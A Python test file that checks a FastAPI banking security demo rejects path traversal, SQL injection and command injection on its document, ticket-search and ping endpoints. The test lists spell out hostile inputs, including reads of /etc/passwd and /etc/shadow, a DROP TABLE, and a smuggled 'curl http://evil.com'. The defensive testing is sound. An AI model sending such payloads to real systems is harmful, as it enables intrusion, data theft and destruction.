"""Basic smoke tests for Cymbal Bank AI Security Demo."""
from fastapi.testclient import TestClient
from app.main import app

client = TestClient(app)


def test_healthz():
    resp = client.get("/healthz")
    assert resp.status_code == 200
    assert resp.json()["status"] == "ok"


def test_index_loads():
    resp = client.get("/")
    assert resp.status_code == 200
    assert "Cymbal Bank AI Security Demo" in resp.text


def test_kb_normal_doc():
    resp = client.get("/api/kb/document?name=welcome.txt")
    assert resp.status_code == 200
    assert "Model Armor" in resp.json()["content"]


def test_kb_default_doc():
    resp = client.get("/api/kb/document")
    assert resp.status_code == 200
    assert "Model Armor" in resp.json()["content"]


def test_kb_other_valid_doc():
    resp = client.get("/api/kb/document?name=wire-proposal-2026.txt")
    assert resp.status_code == 200
    assert "content" in resp.json()


def test_kb_nonexistent_doc():
    resp = client.get("/api/kb/document?name=nonexistent.txt")
    assert resp.status_code == 404
    assert resp.json() == {"detail": "Document not found"}


def test_kb_path_traversal_rejected():
    traversal_payloads = [
        "../../../../etc/passwd",
        "../../etc/hosts",
        "/etc/passwd",
        "/etc/shadow",
        "../main.py",
        "....//....//etc/passwd",
        "..",
        ".",
        "",
        "welcome.txt/../../../../etc/passwd",
        "welcome.txt%00evil",
    ]
    for payload in traversal_payloads:
        resp = client.get("/api/kb/document", params={"name": payload})
        assert resp.status_code == 404, f"Payload {payload!r} should be rejected with 404"
        assert resp.json() == {"detail": "Document not found"}


def test_ticket_search_normal():
    resp = client.get("/api/tickets/search?q=MFA")
    assert resp.status_code == 200
    assert len(resp.json()["results"]) >= 1


def test_ticket_search_empty_query():
    resp = client.get("/api/tickets/search")
    assert resp.status_code == 200
    assert len(resp.json()["results"]) == 4


def test_ticket_search_no_match():
    resp = client.get("/api/tickets/search?q=NonExistentSubject12345")
    assert resp.status_code == 200
    assert len(resp.json()["results"]) == 0


def test_ticket_search_sql_injection_prevented():
    sqli_payloads = [
        "' OR '1'='1",
        "' UNION SELECT 1,tbl_name,sql,'','' FROM sqlite_master--",
        "'; DROP TABLE tickets; --",
        "' OR 1=1 --",
        "admin' --",
        "' UNION SELECT id, customer, subject, status, notes FROM tickets--",
    ]
    for payload in sqli_payloads:
        resp = client.get("/api/tickets/search", params={"q": payload})
        assert resp.status_code == 200
        data = resp.json()
        assert data["query"] == payload
        assert len(data["results"]) == 0

    # Verify tickets table is still intact after DROP TABLE attempt
    verify_resp = client.get("/api/tickets/search")
    assert verify_resp.status_code == 200
    assert len(verify_resp.json()["results"]) == 4


def test_diagnostics_ping_valid_ip():
    resp = client.post("/api/diagnostics/ping", json={"host": "127.0.0.1"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["ok"] is True
    assert data["host"] == "127.0.0.1"
    assert "127.0.0.1" in data["output"]


def test_diagnostics_ping_valid_hostname():
    resp = client.post("/api/diagnostics/ping", json={"host": "localhost"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["ok"] is True
    assert data["host"] == "localhost"


def test_diagnostics_ping_unresolvable_host():
    resp = client.post("/api/diagnostics/ping", json={"host": "nonexistent.example.invalid"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["ok"] is False
    assert data["host"] == "nonexistent.example.invalid"
    assert "output" in data



def test_diagnostics_ping_command_injection_rejected():
    malicious_hosts = [
        "8.8.8.8; id; uname -a",
        "8.8.8.8 && touch /tmp/pwned",
        "8.8.8.8 | cat /etc/passwd",
        "$(id)",
        "`id`",
        "-c 1 127.0.0.1",
        "--help",
        "",
        "   ",
        "8.8.8.8\nid",
        "8.8.8.8;curl http://evil.com",
    ]
    for host in malicious_hosts:
        resp = client.post("/api/diagnostics/ping", json={"host": host, "user_id": "attacker"})
        assert resp.status_code == 400, f"Host {host!r} should be rejected with 400"
        assert resp.json() == {"detail": "Invalid host format"}

